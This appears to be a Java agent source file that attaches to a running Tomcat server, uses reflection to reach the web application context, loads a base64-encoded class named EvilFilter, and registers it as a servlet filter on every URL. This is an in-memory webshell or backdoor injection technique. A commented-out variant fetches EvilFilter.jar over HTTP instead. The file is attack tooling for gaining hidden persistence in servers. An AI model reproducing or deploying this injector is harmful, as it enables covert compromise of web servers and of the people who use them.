package org.example;
import java.lang.instrument.Instrumentation;
import java.lang.instrument.UnmodifiableClassException;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.URL;
import java.net.URLClassLoader;
import java.util.Base64;
import java.util.Set;

public class DynAgent {
    public static void agentmain(String className, Instrumentation inst) throws UnmodifiableClassException {
        boolean win = false;
        while (!win) {
            Set<Thread> threads = Thread.getAllStackTraces().keySet();
            for (Thread t : threads) {
                try {
                    ClassLoader cl = t.getContextClassLoader();
                    Class<?> wCL = Class.forName("org.apache.catalina.loader.WebappClassLoaderBase", false, cl);
                    if (wCL.isInstance(cl)){
                        Field res = wCL.getDeclaredField("resources");
                        res.setAccessible(true);
                        Object resources = res.get(cl);
                        Method getContext = resources.getClass().getDeclaredMethod("getContext");
                        Object context = getContext.invoke(resources);
                        Class<?> stdctxClass = context.getClass();
                        /* Uncomment to use the URLClassLoader instead
                        URL filterJar = new URL("http://localhost:1883/EvilFilter.jar");
                        URLClassLoader ucl = new URLClassLoader(new URL[]{filterJar}, cl);
                        Class<?> c = Class.forName("org.example.EvilFilter", true, ucl);
                        Object myFilter = c.getDeclaredConstructor().newInstance();
                         */
                        String b64 = "..."; // Place b64 in this string!
                        byte[] bytes = Base64.getDecoder().decode(b64);
                        Method m = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
                        m.setAccessible(true);
                        m.invoke(cl, "org.example.EvilFilter", bytes, 0, bytes.length);
                        Class<?> c = Class.forName("org.example.EvilFilter", true, cl);
                        Object myFilter = c.getDeclaredConstructor().newInstance();
                        // 1. Create a FilterDef
                        Class<?> fDC = Class.forName("org.apache.tomcat.util.descriptor.web.FilterDef", true, cl);
                        Object filterDef = fDC.getDeclaredConstructor().newInstance();
                        Method setFilterClass = filterDef.getClass().getMethod("setFilterClass", String.class);
                        setFilterClass.invoke(filterDef, "EvilFilter");
                        Method setFilterName = filterDef.getClass().getMethod("setFilterName", String.class);
                        setFilterName.invoke(filterDef, myFilter.getClass().getName());
                        Class<?> fC = Class.forName("jakarta.servlet.Filter", true, cl);
                        Method setFilter = filterDef.getClass().getMethod("setFilter", fC);
                        setFilter.invoke(filterDef, myFilter);
                        // Add FilterDef to Context
                        Method addFilterDef = stdctxClass.getMethod("addFilterDef", fDC);
                        addFilterDef.invoke(context, filterDef);
                        // 2. Create a FilterMap
                        Class<?> fMC = Class.forName("org.apache.tomcat.util.descriptor.web.FilterMap", true, cl);
                        Object filterMap = fMC.getDeclaredConstructor().newInstance();
                        Method setFilterName2 = filterMap.getClass().getMethod("setFilterName", String.class);
                        setFilterName2.invoke(filterMap, myFilter.getClass().getName());
                        Method setDispatcher2 = filterMap.getClass().getMethod("setDispatcher", String.class);
                        setDispatcher2.invoke(filterMap, "REQUEST");
                        Method addURLPattern2 = filterMap.getClass().getMethod("addURLPattern", String.class);
                        addURLPattern2.invoke(filterMap, "/*");
                        // Add FilterMap to Context
                        Method addFilterMap = stdctxClass.getMethod("addFilterMap", fMC);
                        addFilterMap.invoke(context, filterMap);
                        // 3. Start Filter!
                        Method filterStart = stdctxClass.getMethod("filterStart");
                        filterStart.invoke(context);
                        win = true;
                        break;
                    }
                } catch (Exception e) {
                    continue;
                }
            }
        }
    }
}
